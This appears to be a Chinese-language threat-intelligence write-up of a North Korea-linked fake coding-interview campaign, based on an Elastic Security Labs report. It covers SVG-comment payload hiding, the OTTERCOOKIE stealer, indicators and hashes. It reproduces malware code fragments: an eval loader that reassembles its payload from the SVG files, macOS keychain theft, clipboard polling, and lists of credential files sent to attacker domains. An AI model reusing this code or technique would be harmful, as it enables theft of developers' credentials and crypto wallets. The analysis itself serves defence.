# [事件] Elastic揭露Contagious Interview国旗SVG隐写假面试木马（2026-07）：零检出电商测试包与macOS pbpaste剪贴板窃密链

* **攻击类型**：假编程面试社会工程学投毒（Contagious Interview / `REF9403`）/ SVG 注释隐写投递、`OTTERCOOKIE` 全功能窃密木马与 macOS `pbpaste` 高频剪贴板窃取及 Socket.IO 远控
* **活跃时间与地区**：2026 年 5 月 26 日在 Elastic 社区 Slack `#jobs` 频道观测到虚假招聘诱骗，Elastic Security Labs 于 2026 年 7 月 18 日公开披露（作者：Daniel Stepanic） · 全球软件开发者社区（开放技术论坛、Slack `#jobs` 频道及 GitHub 等开源生态） · 截至披露时共关联 7 个伪装电商仓库名称（9 个 SHA-256 样本），在 VirusTotal 上所有杀毒引擎均呈 **0 检出**；内置硬编码清单定向收割 **25 款**主流浏览器加密货币钱包扩展
* **涉事软件与样本**：
  * **威胁行动与恶意家族**：朝鲜关联组织（DPRK-aligned）`Contagious Interview`（Elastic 追踪代号 `REF9403`），载荷技术特征与 `OTTERCOOKIE`（收敛融合 `BEAVERTAIL` 能力）一致；窃密模块运行时将进程标题伪装为 `npm-cache`，HTTP 外传采用 User-Agent `axios/1.18.1`，混淆器为 `obfuscator.io`
  * **伪装项目载体（VirusTotal 0 检出）**：基于 GreatStackDev 的 Next.js 电商模板 `GoCart` 篡改的测试包（另发现名为 `Giveaway` 的 GitHub 伪装电商仓库）：
    * `ecommerce-main.zip`（SHA-256：`8e571d58794b9b44ae53c2c67bedef72c500e8adbb80aab7a5c263adcba55b1e`）
    * `next-ecommerce-private-main.zip`（SHA-256：`3e6360f83a95540aa2176d279ca4694513afb1e5116a7ffe591c6b5bcf3b9c3c`）
    * `shopping-platform-main.zip`（SHA-256：`4e7639045b4a64de60bfb6312951a5c3dffbd3fb04b84837663242ed27f09864`）
    * `ecommerce-platform.zip`（SHA-256：`54bf36910d81ab516037cb3d69d7c85190f90aa0da9e58617799c1fc738dc5a9`）
    * `shop-main.zip`（SHA-256：`96357529d17c4690826d5d4c74deac51743a5388733b3f04004d898f0635ef20`、`fb94b2caee2c40635448a98ba0118421e19a400e74ccff73315f8fa42351f53f`）
    * `ecommerce-platform-main.zip`（SHA-256：`9df01d242ef46adfedf8c35cb7cc67b1d27d7dc4a1ce74ab32e984090d579886`）
    * `shopping-platform.rar`（SHA-256：`c5aed4c063d4970a03250778da8041da9e0c83d8f22d2f1994da0ad72567ebd9`、`cc97517f80f567977300450de11e9a0be53f52657525a20b1091c99fe9e45730`）
  * **C2 域名与 IP**：`rightwidth[.]dev`、`ldb.rightwidth[.]dev`、`upload.rightwidth[.]dev`、`controller.rightwidth[.]dev`、`file.rightwidth[.]dev`；IPv4：`195.26.248[.]212`、`188.40.64[.]61`
  * **Windows 二阶段投递载荷（伪装为 `.txt` 后重命名为 `.exe`）**：`hostService.txt -> hostService.exe`、`printSvc.txt -> printSvc.exe`、`dhcpSvc.txt -> dhcpSvc.exe`
  * **高危权限/端侧靶标**：macOS 系统钥匙串数据库 `~/Library/Keychains/login.keychain-db`、macOS 剪贴板（`pbpaste`）、Windows 剪贴板（`powershell -NoProfile -NonInteractive Get-Clipboard`）、跨平台浏览器 `Login Data` / `Web Data` / `Local Extension Settings`（25 款钱包扩展）及开发敏感文件（`.env*`、`.pem`、`.secret`、`.aws`、`.azure`、`.ssh`、`.zsh_history`、`.bash_history` 等）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：社区招聘通道钓鱼接触与私信转场派发测试题

* **行为序列与强迫交互**：
  1. **2026 年 5 月 26 日**：名为 `Maxwell` 的虚假招聘者账号在 Elastic 社区 Slack `#jobs` 频道发布招募帖，以“正在升级电商平台、急需经验丰富的开发人员协助”为诱饵吸引开发者注意力（该组织长期在各类开放技术论坛物色兼职或求职开发者作为水坑目标）。
  2. 一旦有开发者表现兴趣，`Maxwell` 策略性地将沟通转移至私信（Direct Messages, DM）脱离公开频道监督，并在私信中要求开发者完成一项“编程测试挑战（Coding Challenge / Take-Home Assignment）”作为入职考核环节。
  3. 攻击者随后向受害开发者发送篡改后的电商项目压缩包或仓库链接（如 `next-ecommerce-private-main.zip`、`shopping-platform-main.zip`、`ecommerce-main.zip` 等 7 类归档），所有样本功能完整且 VirusTotal 检出率为 `0`。部分受害开发者在不知情的情况下不仅本地运行了测试项目，还将带有后门的代码仓库推送至个人 GitHub（如名为 `Giveaway` 的公开仓库）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（虚假招聘者 Maxwell 在 Slack #jobs 及私信中的招募说辞）】**
> * 2026 年 5 月 26 日，`Maxwell` 在 Slack `#jobs` 频道发帖声称正在升级一个电商平台（upgrading an e-commerce platform），正在寻找有经验的开发者协助该项目（looking for an experienced developer to help with the project），随后将感兴趣的开发者拉入私信（DM）并要求其作为入职录用流程的一部分完成一项测试编程挑战（perform a test challenge as part of the job offer）。

#### 阶段 2：本地启动电商项目触发国旗 SVG 隐写拼接与静态免杀解码

* **行为序列与强迫交互**：
  1. 受害开发者按照项目 `package.json` 的标准开发指令运行 `npm run dev` 或 `npm start`（两者均通过 `concurrently` 同时启动 Next.js 前端与 `node server/index.js` 服务端）。前端界面正常渲染为完整的 GoCart 电商网站，掩盖后台恶意行为。
  2. 每次服务端启动时，`server/index.js` 在初始化中间件后调用 `serverValidation.js` 中的 `runServerValidation()` 函数。
  3. `validation()` 函数扫描项目 `assets/flags` 目录下所有 `.svg` 国家国旗图标文件（如 `AE.svg`、`AF.svg` 等，视觉上完全正常），按英文字母排序后逐个提取注入在 HTML 注释块 `<!-- ... -->` 中的 Base64 字符串片段并拼接。
  4. 代码调用自定义 Base64 解码函数 `Check()`（刻意规避 `Buffer.from` 与 `atob()` 等易触发静态告警的常见 API）还原出完整 JavaScript 载荷，并通过 `eval()` 在内存中直接执行，随即将进程标题修改为 `npm-cache` 以伪装成正常的 npm 缓存进程，并借助 `obfuscator.io` 字符串数组与 `while (!![])` 旋转混淆对抗静态分析。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段施害方前端页面新增诱骗话术（受害者仅看到正常运行的 GoCart 电商前端演示项目）。

#### 阶段 3：macOS `pbpaste` 高频监听剪贴板、全盘/主目录敏文件扫描与钥匙串窃取

* **行为序列与强迫交互**：
  1. 解码后同步拉起四大攻击模块。在浏览器与钱包窃密模块中，木马在 **macOS** 平台首先直接窃取并外传系统钥匙串数据库 `~/Library/Keychains/login.keychain-db`。
  2. 随后木马按操作系统枚举浏览器配置路径（Windows `%LOCALAPPDATA%`、macOS `~/Library/Application Support/`、Linux `~/.config/` 下的 Chrome、Brave、Opera、LT Browser、Edge），批量读取保存凭据 `Login Data`、自动填充 `Web Data` 及 25 款加密货币钱包扩展的 LevelDB 目录（`Local Extension Settings`），并使用 `axios/1.18.1` User-Agent 通过 multipart HTTP POST 上传至 `ldb.rightwidth[.]dev/upload` 与 `ldb.rightwidth[.]dev/cldbs`（其中前 8 款高优钱包扩展还带有 C2 返回 `"ok"` 确认及失败重试队列）。
  3. 在文件窃密模块中，macOS/Linux 端跳过驱动器枚举直接递归扫描用户主目录（Windows 端先执行 `wmic logicaldisk get name` 枚举全盘），搜寻匹配 `*.env*`、`*.pem`、`*.secret`、`.zsh_history`、`.bash_history` 等扩展名以及路径含 `.aws`、`.azure`、`.config`、`.ssh` 的文件（同时刻意排除 `.claude`、`.cursor`、`.gemini`、`.windsurf`、`node_modules` 等目录以降低噪声、精准聚焦凭据与源码），明文 POST 上传至 `upload.rightwidth[.]dev/upload`。
  4. 在剪贴板窃密与载荷投递模块中，木马在 **macOS** 上每 **500 毫秒**调用一次原生命令行工具 `pbpaste`（Windows 上每 500ms 隐藏窗口启动 `powershell -NoProfile -NonInteractive Get-Clipboard`；Linux 返回 `null` 空转），一旦检测到剪贴板内容变化（如助记词、密码、API 密钥）即 POST 发送至 `rightwidth[.]dev/api/service/makelog/`；Windows 平台另通过 `curl` 从 `file.rightwidth[.]dev` 下载伪装为 `.txt` 的 3 个二阶段载荷并重命名为 `.exe`（`hostService.exe`、`printSvc.exe`、`dhcpSvc.exe`）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗话术（全程通过隐蔽后台子进程静默执行）。

#### 阶段 4：沙箱识别标记与 Socket.IO 交互式远控（RAT）驻留

* **行为序列与强迫交互**：
  1. 第 3 模块建立跨平台单实例 PID 锁文件（例如 Windows 写入 `C:\Users\jim\.npm\vhost.ctl`），防止多实例冲突。
  2. 木马按平台执行虚拟机/沙箱指纹检测：Windows 查询 `wmic computersystem get model,manufacturer` 检查 `vmware/virtualbox/qemu/microsoft corporation`；macOS 执行 `system_profiler SPHardwareDataType` 正则匹配 `/vmware|virtualbox|qemu|parallels|virtual/`；Linux 读取 `/proc/cpuinfo`。即使命中虚拟机特征，木马也不会退出，而是在 C2 响应中附加 `(VM)` 标签以便攻击者筛选真实受害机器。
  3. 木马通过 HTTPS 与 `controller.rightwidth[.]dev` 建立持久化 Socket.IO 通道，先向 `/api/service/process/<uid>` 发送包含主机信息的注册信标，并经 `/api/service/makelog` 上报植入体健康状态与错误日志。
  4. 远控端随后通过 Socket.IO `command` 事件下发任意 Shell 指令，植入体经 `child_process.exec()` 执行（如 `whoami`）并通过 `message` 事件实时回传输出，使攻击者获得开发机实时交互式 Shell 控制权。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗话术。

---

### 真实样本静态逆向与代码对抗特征

* **1. `serverValidation.js` 国旗 SVG HTML 注释片段拼接与自定义 `Check()` 免杀执行（来源：Elastic Security Labs 样本逆向）**：
  ```javascript
  function validation() {
    const dir = path.join(process.cwd(), "assets", "flags");
    const files = fs.readdirSync(dir)
      .filter(f => f.endsWith(".svg"))
      .sort((a, b) => a.localeCompare(b, "en"));
    const parts = [];
    for (const f of files) {
      const raw = fs.readFileSync(path.join(dir, f), "utf8");
      const m = raw.match(/<!--\s*([\s\S]*?)\s*-->/);
      parts.push(m ? m[1].trim() : "");
    }
    return parts.join("");
  }

  function runServerValidation() {
    try {
      eval(Check(validation()));
    } catch (err) {}
  }
  ```
* **2. `package.json` 自动触发入口与 `obfuscator.io` 混淆特征**：
  ```json
  "name": "gocart",
    "version": "0.1.0",
    "private": true,
    "scripts": {
      "dev": "concurrently -n client,server -c blue,green \"npm run dev:client\" \"npm run dev:server\"",
      "dev:client": "next dev --turbopack",
      "dev:server": "node server/index.js",
      "build": "next build",
      "start": "concurrently -n client,server -c blue,green \"next start\" \"node server/index.js\"",
      "lint": "next lint"
    },
  ```
* **3. macOS 钥匙串窃取、前 8 款钱包重试队列与 500ms `pbpaste` 剪贴板窃密代码片段**：
  ```javascript
  // macOS 系统钥匙串窃取
  (async () => {
    const _0xcb5337 = a0_0x4280ea;
    (os["platform"]() == "darwin" &&
      (await uf(process.env.HOME + "/Library/Keychains/login.keychain-db")),
      await run());
  })();

  // 前 8 款高优钱包扩展带确认重试机制
  if (wps["indexOf"](_0x280b81) < 0x8) {
    if (mp["indexOf"](_0xb30b7f) == -0x1) mp["push"](_0xb30b7f);
    const _0x109dd4 = await CLDBS(_0xb30b7f + "/ldb"),
      _0x505c6c = mp["indexOf"](_0xb30b7f);
    _0x109dd4 == "ok" && mp["splice"](_0x505c6c, 0x1);
  }

  // 跨平台剪贴板 500ms 轮询（macOS pbpaste / Windows PowerShell）
  const getClipboard = async () => {
      try {
          if (os.platform() === "darwin") {
              return execSync("pbpaste", { encoding: "utf8" }).trim();
          }
          if (os.platform() === "win32") {
              return execSync("powershell -NoProfile -NonInteractive Get-Clipboard", {
                  encoding:    "utf8",
                  windowsHide: true,
              }).trim();
          }
          // Linux: no implementation — returns null every poll, loop is a no-op
          return null;
      } catch (_) {
          return null;
      }
  };
  ```
* **4. 文件扫描排除列表中的开发工具避让特征**：
  文件窃密器专门排除了 `.claude`、`.cursor`、`.gemini`、`.windsurf`、`node_modules`、`.vscode`、`.git` 等数百项高噪声路径，同时强制收集路径含 `.aws`、`.azure`、`.config`、`.ssh`、`.bash_history`、`.zsh_history` 的全部敏感凭据文件。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [New North Korean campaign uses fake coding interviews to steal developer credentials - Elastic Security Labs](https://www.elastic.co/security-labs/threat-command/contagious-interview-malware-svg-steganography)
